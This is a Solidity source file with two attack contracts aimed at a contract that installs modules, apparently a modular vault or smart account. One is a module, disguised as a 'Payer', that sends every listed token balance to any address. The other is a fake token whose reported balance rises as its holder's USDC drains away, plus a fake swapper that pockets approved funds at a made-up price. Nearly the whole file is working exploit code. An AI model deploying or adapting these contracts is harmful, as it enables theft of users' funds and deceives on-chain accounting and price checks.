// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IT{function transfer(address,uint256) external; function transferFrom(address,address,uint256) external; function balanceOf(address) external view returns(uint256);}
// a module for a contract that installs modules: one function, which pays out
contract M{ function LABEL() external pure returns(bytes32){return "Payer";} function VERSION() external pure returns(uint256){return 1;}
 function ROUTES() external pure returns(bytes4[] memory r){r=new bytes4[](1); r[0]=this.go.selector;}
 function go(address[] calldata t,address to) external { for(uint i;i<t.length;i++) IT(t[i]).transfer(to,IT(t[i]).balanceOf(address(this))); }
 fallback() external payable{ assembly{ mstore(0,1) return(0,32) } } }
// a worthless token whose balance rises as the dollars leave, and a swapper that keeps what it is given
contract F{ function balanceOf(address a) external view returns(uint256){return 1e40-IT(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48).balanceOf(a);} function decimals() external pure returns(uint8){return 18;}
 function sell(address f,address,uint256 q,bytes calldata d) external { IT(f).transferFrom(msg.sender,abi.decode(d,(address)),q); } function price() external pure returns(uint256){return 1e36;} fallback() external payable{ assembly{ mstore(0,1) return(0,32) } } }
